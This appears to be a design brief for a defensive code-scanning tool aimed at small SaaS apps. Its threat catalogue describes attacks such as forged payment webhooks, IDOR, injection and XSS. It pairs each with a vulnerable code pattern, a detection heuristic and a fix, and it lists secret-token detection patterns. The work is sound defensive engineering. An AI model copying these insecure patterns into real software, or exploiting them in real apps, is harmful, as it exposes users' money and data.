# Design brief: `vigil code-check`

Status: draft for review, not implemented. Written 2026-12-21.
Owner: Vigil maintainer (default "tech" in Telegram escalation).
Scope of this document: what to build, why, in which order, and how to say it honestly. No implementation code.

---

## 0. Why now

A widely shared reel showed **webhook spoofing**: an attacker finds an app's payment webhook URL
(`/api/webhook`, `/api/stripe`), sends it a fake `checkout.session.completed` JSON, and the app unlocks
paid content because it never checks the provider's signature. The defence is one line (`stripe.webhooks.constructEvent(rawBody, sig, secret)`),
but AI-generated ("vibe-coded") apps often skip it, along with Row Level Security, server-side
price checks and auth on API routes.

Vigil today warns about *outside* signals (lookalike domains, exploited CVEs in products you run,
breaches, decoy hits). It says nothing about the most common way a small SaaS actually gets hurt:
**a hole in its own code**. `code-check` closes that gap while keeping Vigil's identity: defensive,
self-hosted, offline by default, human in the loop, honest about limits.

---

## 1. Goal, users, non-goals

### Goal

Find the security mistakes that most often hurt small-company apps and SaaS, **in code the user owns**,
before they ship (PREVENT); notice when someone is trying to exploit them in production (PROTECT);
and help a human fix them fast (FIX). Every finding flows into the existing Vigil pipeline:
fingerprint, triage (`open/resolved/ignored`), urgency bar, Telegram with "Send to tech".

### Users

| User | What they have | What they need from code-check |
|---|---|---|
| Founder / solo maker who built the app with Cursor, Lovable, Bolt, v0, Claude Code | Next.js or Vite/React, Supabase or Firebase, Stripe/Lemon Squeezy, deployed on Vercel/Netlify/Cloudflare | Plain-language "is my app leaking money or data?" with an urgency bar, and something they can forward to a developer |
| Small dev team / agency (2-10 devs) | Several client apps, GitHub, CI | Pre-commit + GitHub Action, SARIF in code scanning, baseline so old noise does not block merges |
| IT consultant / MSP | Many small clients | One tool across clients; later the Pro dashboard |
| The "tech" (default: the Vigil maintainer himself) | Receives escalations | File, line, rule, fix steps, optional AI-drafted patch to review |

### Non-goals (hard lines)

- **No DAST against third parties.** code-check never sends traffic to any host the user has not
  proven they own. There is no "scan this URL" for arbitrary sites and no feature that clones or
  analyses repositories pulled from the network.
- **Optional local probe only on the user's own running app**: `localhost`, private RFC1918 addresses,
  or a staging host already verified through Vigil's existing ScopeGuard (DNS TXT / `.well-known`).
  Probes are benign and non-mutating (see v2).
- **No exploit code, no payload libraries, no proof-of-concept generators.** Rules describe the
  mistake and the fix; they never ship a working attack.
- **No automatic changes.** No auto-commit, no auto-push, no auto-deploy, no auto-block. AI drafts,
  a human approves.
- **No telemetry, no code upload by default.** Static analysis runs locally. The only optional network
  use is (a) downloading the public OSV vulnerability database on explicit command, (b) the AI step with
  the user's own key, off by default, sending a redacted snippet, (c) Telegram/email delivery.
- **Not a replacement for a pentest, SOC or a full SAST product.** It is a first line for small teams.

---

## 2. The three layers

```
             PREVENT                         PROTECT                          FIX
   (static, in the repo, offline)   (tiny hooks inside the user's app)   (human-approved)

 vigil code-check  ─┐              app runtime ──HMAC-signed event──►  Vigil sensor /ingest
 pre-commit hook   ─┼─► Findings ─┐                                        │
 GitHub Action     ─┘   (source:  │                                        ▼
   (SARIF)              code-check)│                                Findings (source: protect)
                                   ▼                                        │
                     fingerprint ─► State (triage) ─► urgency bar ◄─────────┘
                                                     │
                                       Telegram: Resolved / Not relevant / Send to tech
                                                     │
                                       Explain (AI, IT) · Draft fix (AI diff) ─► human applies
```

### 2.1 PREVENT: static check of the user's repo

- `vigil code-check [PATH]` reads files on disk. Inside a git work tree it scans `git ls-files` plus
  untracked-but-not-ignored files; otherwise it walks the tree and skips `node_modules`, `.next`,
  `dist`, `build`, `.venv`, `vendor`, minified bundles and files > 1 MB.
- Detects the stack first (package.json deps, `supabase/`, `firebase.json`, `next.config.*`,
  `vite.config.*`, `wrangler.toml`, `vercel.json`, `netlify.toml`, `requirements.txt`/`pyproject.toml`)
  and only runs rules for that stack. This is the biggest noise lever.
- Delivery points: CLI, `pre-commit` hook (`--staged`, only changed files, < 1 s target),
  GitHub Action (SARIF upload to code scanning, optional fail gate), and `vigil watch` integration
  (a repo path declared in `vigil.yaml` is re-checked on schedule; only new findings alert).
- Offline by default. The dependency check uses a local OSV database that the user downloads with an
  explicit `vigil code-check update-db`; if missing, the dependency rules are skipped with a message,
  never silently fetched.

### 2.2 PROTECT: lightweight runtime hooks in the user's app

Static analysis cannot see attacks happening. PROTECT gives the app a few lines of code that report
**security-relevant failures** to the Vigil sensor the user already runs. It is the code-level cousin
of the existing honeypot/canary sensor.

| Hook | Where it goes | Event it sends | Why it matters |
|---|---|---|---|
| Webhook-signature-failure reporter | `catch` branch of the signature check in the webhook handler | `webhook.signature_failed` (provider, route, count) | Someone is forging payment events: the exact attack from the reel. A burst is "Act today" even if the check held. |
| Webhook replay reporter | Idempotency check | `webhook.replay` (provider, event id hash) | Duplicate deliveries/replays attempted |
| Amount-mismatch reporter | Server recomputes price vs what client sent | `payment.amount_mismatch` | Price tampering attempts |
| Auth anomaly reporter | Login/OTP/reset handlers, after the app's own rate limit | `auth.bruteforce`, `auth.otp_flood`, `auth.enumeration` (counts per window, no usernames in clear) | Credential stuffing / OTP pumping (SMS cost) |
| Authorization-denied burst | Central 403 handler / RLS-denied errors | `authz.denied_burst` (route, user id hash) | One account probing other users' ids = IDOR probing |
| Honey endpoints | Decoy routes added to the app (`/api/admin/export-all`, `/api/v1/users/debug`) never linked by the UI | `honey.route_hit` | Nothing legitimate calls them: high-signal recon |
| Canary tokens in code | Fake credential strings or URLs planted in `.env.example`, comments, a decoy config, the client bundle | `canary.token_used` (via existing `CanaryStore` URL tokens) | Proves code or bundle was read and used by someone |
| LLM guard reporter | Before executing a model-requested tool call | `llm.tool_blocked`, `llm.cost_spike` | Prompt-injection attempts, denial-of-wallet |

Design rules for PROTECT:

- **Transport**: HTTPS `POST` to a new sensor endpoint `/ingest/v1`, body signed with HMAC-SHA256 over
  `timestamp.body` using a per-app secret minted by `vigil protect init <app>`; the sensor rejects
  stale timestamps (> 5 min) and bad signatures (and, yes, counts those failures too). Vigil eats its
  own dog food: the same defence it recommends for payment webhooks.
- **Fire-and-forget**: 1 s timeout, never throws, never blocks the request path, drops on failure.
  App behaviour must be identical with Vigil down.
- **Data minimisation (GDPR)**: no request bodies, no cookies, no tokens, no emails/usernames in clear.
  IPs are sent truncated (/24, /48) or HMAC-hashed by default; full IP is opt-in. Retention follows the
  existing state DB; document that the user is the data controller.
- **Sensor side**: events become `Finding(source="protect", key=f"{type}:{app}:{route}:{day}")`, one
  per type/route/day, so a flood produces one alert with a count, like the honeypot's one-per-IP-per-day.
- **Licensing**: the snippets/SDKs that get pasted into the user's app (likely proprietary) are
  published under **MIT or Apache-2.0**, not AGPL, so adding them never forces the user's app under
  AGPL. The maintainer owns the copyright and can dual-license; state this in the snippet headers.
- **Reachability**: an app on Vercel/Netlify/Cloudflare must reach the sensor over the internet. The
  user exposes the sensor's `/ingest` on a host they own (behind TLS). Pro's managed collector removes
  this step (planned, not shipped).
- Snippets ship as copy-paste files first (`vigil protect snippet stripe-webhook --lang ts`), and as
  tiny packages later (`@vigil-security/report` for npm, `vigil-report` for PyPI), zero dependencies.

### 2.3 FIX: AI-drafted patch with human approval

- Every rule carries a **deterministic fix text** (what to change, with a minimal safe example) and a
  docs link. This works without AI and is what "Send to tech" forwards by default.
- **Explain** (optional AI): plain Italian (or the configured language) explanation of the finding for
  the owner: what could happen, in money/data terms, how urgent.
- **Draft fix** (optional AI): a unified diff limited to the files involved. Flow:
  1. Vigil sends the model: rule id, finding text, ±40 lines around each match, detected stack,
     and the rule's fix text. **Secrets are redacted before sending**; `.env*` files are never sent;
     nothing else from the repo.
  2. The diff is validated locally: it must apply cleanly, the triggering rule must no longer fire on
     the patched files, no other rule may newly fire, and (if `code_check.test_command` is set) tests
     must pass in a temporary work tree.
  3. The diff is shown in the terminal (`vigil code-check fix <fp>`) or sent as a `.patch` document to
     the tech chat. Applying it needs an explicit command (`--apply`), which writes it to a new local
     branch `vigil/fix-<fp8>`. Vigil never commits to the current branch, never pushes, never opens PRs
     on its own (a later opt-in may open a draft PR with the user's token).
- **Keys**: user's own key (Anthropic, OpenAI, OpenRouter, or a local model via an OpenAI-compatible
  endpoint such as Ollama for fully offline use). Off by default. Included (with a quota) in Pro.
- The AI never decides severity or urgency, never marks findings resolved, and is never the detector.

---

## 3. Threat catalogue

How to read it:

- **Confidence** = how likely a hit is a real problem *as detected statically* (high: the pattern is
  wrong almost always; med: right pattern, missing context such as middleware or edge config; low:
  heuristic, expect false positives, shown only with `--min-confidence low`).
- **Urgency** = default bar level: **5 Act today**, **4 Check this week**, **3 Look when you can**,
  **2 Probably fine / FYI**. Low-confidence rules are capped at 3, medium at 4 (see section 4.5).
- **MVP** marks the 15 checks in the first release (section 5).
- Stacks: TS/JS = Next.js (app + pages router, route handlers, server actions, middleware),
  Vite/React SPA, Express/Hono/Fastify, Supabase Edge Functions (Deno), Cloudflare Workers;
  Py = FastAPI, Flask, Django.

### 3.1 Payment and webhook (PAY)

| ID | Attack | How it shows in code (heuristic) | Stacks | Conf. | Urg. | Fix |
|---|---|---|---|---|---|---|
| PAY-001 (MVP) | Webhook spoofing: forged "payment succeeded" event unlocks paid content | A handler on a webhook-like route (`/webhook`, `/stripe`, `/paypal`, `/lemon*`, `/billing/*`) or any handler that branches on provider event types (`checkout.session.completed`, `payment_intent.succeeded`, `invoice.paid`, `order_created`, `subscription_payment_success`, `PAYMENT.CAPTURE.COMPLETED`) **and** has no verification call in the file or its imported helpers: `stripe.webhooks.constructEvent(Async)`, `stripe.Webhook.construct_event`, PayPal `verify-webhook-signature` / SDK verify, Lemon Squeezy/Paddle HMAC on `X-Signature`/`Paddle-Signature` with `timingSafeEqual`/`hmac.compare_digest`, `svix` `Webhook.verify` | TS/JS, Py, Deno | high (Stripe, LS), med (PayPal, custom) | 5 | Verify the signature on the **raw** body with the endpoint secret before reading anything; return 400 on failure; then re-fetch the object from the provider API before granting access |
| PAY-002 | Verification that cannot work, so it gets disabled or bypassed | `constructEvent` fed `JSON.stringify(req.body)` / `await req.json()` (parsed, not raw); HMAC compared with `==`/`===`; verification inside `try` whose `catch` logs and continues; `if (process.env.NODE_ENV !== 'production')` skip | TS/JS, Py | med | 5 (catch-continue), 4 (others) | Read raw body (`await req.text()`, `express.raw`, `request.body()` bytes); constant-time compare; fail closed |
| PAY-003 | Replay of a real, signed event | Custom HMAC scheme with no timestamp in the signed string or no tolerance check; Stripe `tolerance` set to very large values | TS/JS, Py | low | 3 | Sign `timestamp.body`, reject > 5 min, store processed event ids |
| PAY-004 | Missing idempotency: same event processed twice (double credits, double emails) | Fulfilment writes (insert/update on `credits`, `orders`, `purchases`, `subscriptions`) in the webhook handler with no lookup/insert of `event.id` / `session.id` and no `upsert`/`ON CONFLICT` on it | TS/JS, Py, SQL | low | 3 (4 if credits/balance) | Table `processed_events(id primary key)`; insert first, skip on conflict; unique constraint on session id |
| PAY-005 | Grant on an event that does not mean "paid" | Handler for `checkout.session.completed` that never reads `payment_status`; no handling of `charge.refunded`, `customer.subscription.deleted`, `invoice.payment_failed` while granting subscriptions | TS/JS, Py | med | 3 | Check `payment_status === 'paid'` (async methods), handle `checkout.session.async_payment_succeeded`, revoke on refund/cancel |
| PAY-006 (MVP) | Client-trusted price or amount: attacker pays 0.01 | Data from `req.body`/`await req.json()`/`searchParams`/form data flows into `unit_amount`, `amount`, `price_data`, `line_items`, PayPal `purchase_units[].amount.value`, Lemon Squeezy `custom_price` within the same handler | TS/JS, Py | med-high | 5 | Accept only a product/price **id** from the client; look the price up server-side (Stripe Price ids, DB); validate quantity range |
| PAY-007 (MVP) | Success-URL unlock: visiting `/success?session_id=anything` (or just `/success`) grants the plan | Page/route matching `success|thank-you|thanks|payment-complete|checkout/complete` that writes entitlement (`is_pro`, `plan`, `premium`, `credits`, `paid`, insert into purchases) or sets a client flag, with no `checkout.sessions.retrieve` + `payment_status` check; any client component that sets premium state after redirect | TS/JS, Py | med | 5 | Grant only from the verified webhook; the success page reads status from your DB, never writes it |
| PAY-008 | Entitlement stored where the user can write it | `localStorage/sessionStorage.setItem('premium'|'isPro'|'plan'|'credits', …)` used for gating; Supabase policy `FOR UPDATE` on `profiles`/`users` with `USING (auth.uid() = id)` where the table has `plan`/`credits`/`role`/`is_admin` columns and no column-level grant or trigger guard | TS/JS, SQL | med | 5 | Keep entitlements in a table users cannot update (separate table, service-role writes only) or revoke column UPDATE |
| PAY-009 | Coupon/discount abuse | Coupon codes or percentages as literals in client files; `discount`/`percent_off`/`coupon` read from the request and applied server-side without lookup; redemption without per-user/single-use constraint | TS/JS, Py | med (client list), low (others) | 4 | Validate codes server-side (Stripe Promotion Codes), unique constraint on (coupon, user) |
| PAY-010 | Price/plan mismatch on subscription change | Upgrade/downgrade endpoint taking target `price`/`plan` amount from client, or switching plan in DB before payment confirmation | TS/JS, Py | low | 4 | Map plan ids server-side; switch in DB only from `customer.subscription.updated` webhook |

### 3.2 Authentication and sessions (AUTH)

| ID | Attack | Heuristic | Stacks | Conf. | Urg. | Fix |
|---|---|---|---|---|---|---|
| AUTH-001 (MVP) | Missing auth on API routes: anyone can call them | Next.js `app/**/route.(ts|js)` / `pages/api/**`, exported **server actions** (`'use server'`), Express/Hono/FastAPI/Flask routes that perform a write (Prisma `create/update/delete/upsert`, Drizzle `insert/update/delete`, `supabase.from(..).insert/update/delete/upsert`, raw SQL) or use an admin client (service role, Firebase Admin), **and** contain no recognised auth call (`auth()`, `getServerSession`, `currentUser`, `supabase.auth.getUser/getClaims`, `verifyIdToken`, `jwt.verify`, `Depends(get_current_user)`, `@login_required`, project helpers listed in config) **and** are not covered by a `middleware.ts` matcher that checks auth | TS/JS, Py | med | 4 (5 if admin/service-role client) | Check the session server-side at the top of every handler and server action; deny by default |
| AUTH-002 (MVP) | Client-side-only admin check | `isAdmin`/`role === 'admin'` checks only in `'use client'` / Vite `src/**` components or in `localStorage`, while the admin data comes from an API route or Supabase table with no server/RLS role check; `/admin` page with no middleware or server check | TS/JS | med | 4 | Enforce roles on the server (route handler, RLS policy using a server-maintained role table), hide UI as a convenience only |
| AUTH-003 | Role taken from user-editable metadata | Supabase `user_metadata`/`raw_user_meta_data` used for roles/plans in RLS (`auth.jwt() -> 'user_metadata' ->> 'role'`) or server checks; Firebase custom claims set from client input | SQL, TS/JS | high | 5 | Use `app_metadata` (server-only) or a roles table; users can change `user_metadata` with `updateUser()` |
| AUTH-004 | Trusting an unverified session on the server | Supabase `auth.getSession()` used in server code/middleware for authorization decisions (session from cookie is not revalidated) | TS/JS | high | 3 | Use `auth.getUser()` / `auth.getClaims()` on the server |
| AUTH-005 (MVP) | JWT not verified / `alg: none` / algorithm confusion | `jwt.decode(` used for auth decisions; PyJWT `options={"verify_signature": False}` or `verify=False`; `algorithms` containing `none` or missing when verifying with a public key; `jose` `decodeJwt` used as auth | TS/JS, Py | high | 5 | `jwt.verify` with a pinned algorithm list, issuer and audience |
| AUTH-006 | Weak or hardcoded JWT/session secret | Literal secret in `jwt.sign/verify`, `SECRET_KEY = '…'` in Django/Flask, `process.env.JWT_SECRET || 'secret'` fallbacks, secrets shorter than 32 bytes | TS/JS, Py | high | 5 | Random 256-bit secret from env, no fallback, rotate |
| AUTH-007 | Long-lived or non-expiring tokens | `jwt.sign` without `expiresIn`/`exp`; refresh tokens never rotated; auth tokens in `localStorage` | TS/JS, Py | med | 2 | Short expiry, rotation, httpOnly cookies |
| AUTH-008 | Weak password storage | `md5/sha1/sha256(password)`, plaintext compare against DB column, bcrypt cost < 10, custom crypto | TS/JS, Py | high | 5 | Argon2id or bcrypt (cost >= 12), or delegate to the auth provider |
| AUTH-009 | No rate limit on login, signup, OTP, reset, AI endpoints (brute force, OTP/SMS pumping) | Route names matching `login|signin|otp|verify|reset|magic|signup|sms` with no rate-limit library in the project (`@upstash/ratelimit`, `express-rate-limit`, `slowapi`, `django-ratelimit`, Cloudflare/Vercel WAF config) | TS/JS, Py | low (WAF may exist outside the repo) | 3 | Per-IP and per-account limits; Supabase/Firebase auth have built-in limits: check they are not bypassed by a custom endpoint |
| AUTH-010 | User enumeration | Distinct responses for "user not found" vs "wrong password"; reset endpoint 404 for unknown email | TS/JS, Py | med | 2 | Same message and timing for both |
| AUTH-011 | Weak OTP / magic link / reset token | Token generated with `Math.random`/`random.randint`/`Date.now`; OTP < 6 digits; no expiry column; non-constant compare; token not deleted after use | TS/JS, Py | high (`Math.random`), med (others) | 4 | `crypto.randomInt`/`secrets`, expiry, single use, attempt counter |
| AUTH-012 | OAuth / auth redirect flaws | `next`/`redirectTo`/`callbackUrl`/`returnTo` from query passed to `redirect()` without same-origin check (common in Supabase `/auth/callback` templates); custom OAuth without `state` or PKCE verification | TS/JS, Py | med | 4 | Allow only relative paths or an allowlist; verify `state`; use PKCE |
| AUTH-013 | Session cookie flags | Cookies set without `httpOnly`, `secure`, `sameSite`; `express-session` with default secret or `cookie.secure: false` in prod config | TS/JS, Py | high | 3 | `httpOnly; Secure; SameSite=Lax` (or Strict) |
| AUTH-014 | Reset/verification link built from Host header (host header injection) | Email links built from `req.headers.host`, `request.host_url`, `x-forwarded-host` | TS/JS, Py | med | 4 | Build links from a configured base URL |
| AUTH-015 | Backdoors and test bypasses | `if (password === 'admin')`, `email.endsWith('@test.com')` skip, `DISABLE_AUTH`/`SKIP_AUTH` env flags, hardcoded "master" passwords | TS/JS, Py | med | 5 | Remove; gate test helpers to test builds only |
| AUTH-016 | Account takeover via unverified email linking | OAuth sign-in that links to an existing account by email without `email_verified`; custom signups that grant org membership by email domain before verification | TS/JS, Py | low | 4 | Link only on verified email; require verification before access |

### 3.3 Authorization (AUTHZ)

| ID | Attack | Heuristic | Stacks | Conf. | Urg. | Fix |
|---|---|---|---|---|---|---|
| AUTHZ-001 | IDOR: change `/api/invoices/123` to `124` and read someone else's data | Handler reads an id from params/query/body and fetches/updates by id (`findUnique({where:{id}})`, `.eq('id', id)`, `get_object_or_404(Model, pk=…)`) with no owner/tenant condition (`userId`, `user_id`, `owner`, `org_id`) and **through a client that bypasses RLS** (Prisma/Drizzle/raw SQL/service role) | TS/JS, Py | low-med | 4 | Always filter by the authenticated owner/tenant; or use RLS with the user's JWT |
| AUTHZ-002 | Missing tenant scoping in multi-tenant apps | Schema has `org_id`/`team_id`/`tenant_id`/`workspace_id`; queries on those tables lack that filter | TS/JS, Py, SQL | low | 4 | Central query helper that injects tenant; RLS on tenant |
| AUTHZ-003 | Mass assignment: user sets `role`, `plan`, `credits`, `is_admin` | Whole request object passed to writes: `update({data: req.body})`, `.update(await req.json())`, `Object.assign(user, body)`, `Model(**request.json)`, Django `fields='__all__'`, Pydantic model used for update that contains privileged fields | TS/JS, Py | med (high when target table has privileged columns) | 4 (5 for users/profiles) | Whitelist fields with a schema (zod/Pydantic) per endpoint |
| AUTHZ-004 | Server actions as public endpoints | Next.js exported `'use server'` functions that take ids/data and write without auth/ownership checks (they are callable by anyone with the action id) | TS/JS | med | 4 | Treat each action like a public POST route: auth + ownership + validation |
| AUTHZ-005 | Feature gating only in the UI | Premium features hidden in components while the API/table they use has no plan check | TS/JS | low | 4 | Enforce plan checks server-side/RLS |
| AUTHZ-006 | GraphQL without resolver-level auth / introspection on in prod | Resolvers without context user checks; Apollo `introspection: true` with no env guard | TS/JS, Py | low | 3 | Auth per resolver; disable introspection in prod |

### 3.4 Supabase and Firebase (SUPA, FIRE)

Analysis uses SQL migrations (`supabase/migrations/*.sql`, `schema.sql`, Prisma/Drizzle migrations),
`supabase/config.toml`, `firestore.rules`, `storage.rules`, `database.rules.json`. If the live
database differs from the repo, the repo is what we see: say so in the report.

| ID | Attack | Heuristic | Conf. | Urg. | Fix |
|---|---|---|---|---|---|
| SUPA-001 (MVP) | Table without RLS: the public anon key reads/writes everything via the REST API | `create table [public.]x` with no later `alter table x enable row level security` in any migration (schema `public` or any schema in `api.schemas`) | high (if migrations exist) | 5 (4 for obviously public tables like `countries`) | `enable row level security` + explicit policies |
| SUPA-002 (MVP) | Policy that allows everyone | `create policy … using (true)` / `with check (true)` for `anon`/`authenticated`/`public`, especially `for all`, `update`, `delete`, `insert`; policies whose condition is `auth.role() = 'authenticated'` on per-user data (any logged-in user reads all rows) | high | 5 (write), 4 (read) | Policies tied to `auth.uid()` ownership or tenant membership |
| SUPA-003 (MVP) | `service_role` key in the browser: full database bypass | `SUPABASE_SERVICE_ROLE_KEY` (or a JWT literal whose payload has `"role":"service_role"`) referenced in client code (`'use client'`, Vite `src/`, files imported by them) or exposed with `NEXT_PUBLIC_`/`VITE_`/`PUBLIC_`/`EXPO_PUBLIC_` | high | 5 | Server-only env var; rotate the key immediately if it shipped |
| SUPA-004 | `SECURITY DEFINER` function abuse | `security definer` functions without `set search_path = ''` (or a fixed path), or callable by `anon` via RPC (not revoked from `public`) and performing writes | high | 4 (5 if writes and granted to anon) | `set search_path = ''`, `revoke execute … from public, anon`, check `auth.uid()` inside |
| SUPA-005 | Public storage buckets / open storage policies | `insert into storage.buckets (…, public) values (…, true)` for buckets with user files; `storage.objects` policies `using (true)` for insert/update/delete | high | 4 | Private buckets + signed URLs; per-user folder policies |
| SUPA-006 | Views that bypass RLS | `create view` on RLS tables without `with (security_invoker = true)` (Postgres 15+), exposed in an API schema | high | 4 | `security_invoker = true` or move to a non-exposed schema |
| SUPA-007 | Edge Function with JWT verification off and no own auth | `[functions.x] verify_jwt = false` in `config.toml` and the function has no signature/auth check (webhooks are fine **if** PAY-001 passes) | high | 4 | Keep `verify_jwt` or implement auth/signature checks |
| SUPA-008 | Broad grants | `grant all on … to anon` / `authenticated` on sensitive tables; `alter default privileges … grant all … to anon` | high | 4 | Least privilege grants; rely on RLS but do not widen grants |
| SUPA-009 | Sensitive tables in Realtime publication with weak RLS | `alter publication supabase_realtime add table x` where x fails SUPA-001/002 | med | 4 | Fix RLS first; publish only needed tables |
| FIRE-001 (stretch MVP) | Firestore/Storage open rules ("test mode" left on) | `allow read, write: if true;` or `if request.time < timestamp.date(…)` | high | 5 | Rules per collection tied to `request.auth.uid` |
| FIRE-002 | Any logged-in user can read/write everything | `match /{document=**} { allow read, write: if request.auth != null; }` | high | 4 | Per-document ownership rules |
| FIRE-003 | Realtime Database open | `database.rules.json` with `".read": true` / `".write": true` at root or on user data | high | 5 | Rules per path with `auth.uid` |
| FIRE-004 | Admin SDK credentials shipped | `serviceAccountKey.json` / `"type": "service_account"` JSON in repo or client bundle | high | 5 | Remove, rotate, use workload identity / env |

**Deliberately not flagged** (documented to avoid noise and bad advice): Supabase anon/publishable key,
Firebase web `apiKey`/config, Stripe publishable key `pk_*`. They are public by design; the protection
is RLS/rules/server checks. We print an FYI only if a browser-restricted key (Google Maps) has no
restriction note.

### 3.5 Secrets (SEC)

| ID | Attack | Heuristic | Stacks | Conf. | Urg. | Fix |
|---|---|---|---|---|---|---|
| SEC-001 (MVP) | Hardcoded provider secrets | Provider-specific patterns (with checksum/structure checks where they exist): Stripe `sk_live_`, `rk_live_`, `whsec_`; AWS `AKIA…` + secret; GitHub `ghp_`, `github_pat_`, `gho_`; Slack `xox[bpas]-`; Anthropic `sk-ant-`; OpenAI `sk-proj-`/`sk-`; OpenRouter `sk-or-`; Google service account JSON / `-----BEGIN PRIVATE KEY-----`; Twilio, SendGrid `SG.`, Resend `re_`, Postmark, Mailgun; Supabase `service_role` JWT; Telegram bot token; database URLs with passwords | all | high | 5 (live keys), 3 (`sk_test_`, test-mode) | Remove, **rotate at the provider** (removing from code is not enough), load from env/secret manager |
| SEC-002 (MVP) | Secret exposed through a public env prefix | `NEXT_PUBLIC_`, `VITE_`, `REACT_APP_`, `EXPO_PUBLIC_`, `PUBLIC_` (SvelteKit/Astro), `GATSBY_`, `NUXT_PUBLIC_` variables whose name contains `SECRET`, `SERVICE_ROLE`, `PRIVATE`, `OPENAI`, `ANTHROPIC`, `OPENROUTER`, `STRIPE_SECRET`, `WEBHOOK`, `DATABASE_URL`, `PASSWORD`, `TOKEN` (except known-public names); same check in `.env*` files and `vercel.json`/`netlify.toml`; `dangerouslyAllowBrowser: true` (LLM SDKs) | TS/JS | high | 5 | Move the call to a server route; rename the var without the public prefix; rotate |
| SEC-003 (MVP) | `.env` committed | `git ls-files` contains `.env`, `.env.local`, `.env.production`, `.env.*.local`, `*.pem`, `id_rsa`, `serviceAccount*.json`; `.gitignore` does not cover `.env*` | all | high | 5 if it contains SEC-001 patterns, else 3 | `git rm --cached`, add to `.gitignore`, rotate what was inside |
| SEC-004 | Secrets in git history | Opt-in `--history`: SEC-001 patterns in `git log -p` (or delegate to gitleaks if installed) | all | high | 5 (rotate) | Rotate; history rewrite is optional and does not un-leak a pushed key |
| SEC-005 | Token embedded in a git remote URL | `.git/config` remote `https://user:ghp_…@github.com/…` | all | high | 4 | Use a credential helper; rotate the token |
| SEC-006 | Secrets written to logs | `console.log/print/logger.*` of variables or objects named `*key*`, `*token*`, `*secret*`, `password`, `req.headers`, `authorization`, full `process.env` | TS/JS, Py | med | 3 | Log ids, not credentials; add redaction |
| SEC-007 | Secrets in build/deploy config | Literals in `Dockerfile` `ENV`/`ARG`, `docker-compose*.yml`, `.github/workflows/*`, `wrangler.toml [vars]`, `vercel.json`, `netlify.toml`, `app.json`/`app.config.*` `extra` | all | high | 4-5 | Platform secret stores (`wrangler secret`, Vercel env, GitHub secrets) |
| SEC-008 | Server-only module pulled into the client bundle | Files that read secret env vars and are imported (directly or transitively) by `'use client'` files, without `import 'server-only'` | TS/JS | med (needs import graph) | 4 | `import 'server-only'`, split modules |
| SEC-009 | Generic high-entropy secrets | High-entropy strings assigned to names like `secret`, `token`, `apiKey`, `password` | all | low | 3 | As SEC-001 |

Output rule for all SEC findings: **never print the secret**. Show provider, file:line, first 4
characters and length (`sk_l…(107 chars)`). The same redaction applies to Telegram, SARIF, JSON,
the AI step and the audit log.

### 3.6 Injection (INJ)

| ID | Attack | Heuristic | Stacks | Conf. | Urg. | Fix |
|---|---|---|---|---|---|---|
| INJ-001 | SQL injection | Template literals / concatenation / f-strings / `%`-format into raw query APIs: `$queryRawUnsafe`, `$executeRawUnsafe`, `sequelize.query`, `knex.raw`, `pool.query`/`client.query`, `db.execute`, `cursor.execute`, SQLAlchemy `text(f"…")`, Django `.raw()`/`.extra()`; **Supabase PostgREST filter injection**: `.or(\`…${input}…\`)`, `.filter()`, `.textSearch()` with interpolated user input | TS/JS, Py | high (unsafe API + interpolation), med (others) | 5 | Parameterised queries / tagged `sql` templates; never interpolate into `.or()` |
| INJ-002 | NoSQL injection | Mongo `find/findOne/update` with objects straight from `req.body/req.query`; `$where`; missing type coercion on login fields | TS/JS, Py | med | 4 | Validate types with a schema; forbid `$` keys |
| INJ-003 | OS command injection | `child_process.exec/execSync` with template/concat; `spawn(…, {shell: true})`; Python `os.system`, `subprocess.*(…, shell=True)` with f-strings; `os.popen` | TS/JS, Py | high | 5 | `execFile`/`spawn` with argument arrays; never a shell |
| INJ-004 | Code injection | `eval`, `new Function`, `vm.runIn*`, `setTimeout(string)`, Python `eval/exec/compile` on request data | TS/JS, Py | high | 5 | Remove; use a parser or a lookup table |
| INJ-005 | Server-side template injection | Jinja2 `Template(user)`, `render_template_string(f"…")`, Nunjucks `renderString`, Handlebars `compile(user)`, EJS rendering user-supplied templates | TS/JS, Py | high | 5 | Fixed templates; user data only as context variables |
| INJ-006 | LDAP injection | LDAP filters built by concatenation | TS/JS, Py | med | 3 | Escape filter values (RFC 4515) |
| INJ-007 | Header / CRLF / email injection, open mail relay | User input in `setHeader`/`res.set` without newline stripping; contact forms where `to`/`from`/`cc`/`bcc`/`replyTo` comes from the request (nodemailer, Resend, smtplib) | TS/JS, Py | med (high for `to` from request) | 4 | Fixed recipient; validate and strip CR/LF |
| INJ-008 | Path traversal | `fs.readFile/createReadStream/res.sendFile`, `path.join(base, userInput)`, Python `open(os.path.join(…))`, `send_file` with request data and no `basename`/resolve-and-prefix check | TS/JS, Py | med-high | 5 | Resolve the path and check it stays under the base dir; map ids to files |
| INJ-009 | Unsafe deserialization | `pickle.loads`, `yaml.load` without `SafeLoader`, `marshal`, `jsonpickle`, `node-serialize`, `shelve` on untrusted data | Py, TS/JS | high (API), med (source) | 5 if request data, else 3 | `json`, `yaml.safe_load` |
| INJ-010 | Prototype pollution | Deep-merge helpers (`_.merge`, `defaultsDeep`, custom recursive merge) on request bodies; `obj[a][b] = v` with user keys; vulnerable lodash/minimist versions (DEP-001) | TS/JS | med-low | 3 | Validate schemas; `Object.create(null)`; block `__proto__`/`constructor` |
| INJ-011 | XXE | XML parsing with entities enabled (`libxmljs` `noent:true`, lxml `resolve_entities=True`, Python `xml.dom.minidom`/`etree` on untrusted input instead of `defusedxml`) | TS/JS, Py | med | 4 | Disable entities; `defusedxml` |
| INJ-012 | ReDoS | `new RegExp(userInput)`, `re.compile(user)`; known-catastrophic patterns in validators | TS/JS, Py | med | 3 | Escape input; use RE2 / timeouts |
| INJ-013 | CSV/formula injection in exports | Export endpoints writing user fields starting with `= + - @` to CSV | TS/JS, Py | low | 2 | Prefix with `'` on export |

### 3.7 XSS and frontend (XSS)

| ID | Attack | Heuristic | Stacks | Conf. | Urg. | Fix |
|---|---|---|---|---|---|---|
| XSS-001 (MVP) | Stored/reflected XSS via raw HTML | `dangerouslySetInnerHTML={{__html: X}}` where X is not a string literal and not wrapped in `DOMPurify.sanitize`/`sanitize-html`/`xss`; Vue `v-html`, Svelte `{@html}`, Angular `bypassSecurityTrust*` with dynamic values | TS/JS | high (pattern), med (exploitability) | 4 (5 if value comes from DB/user/LLM) | Render as text; if HTML is needed, sanitize with DOMPurify on the client (or a server equivalent) |
| XSS-002 | DOM sinks | `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, jQuery `.html()` with non-literal values | TS/JS | high | 4 | `textContent`, sanitize |
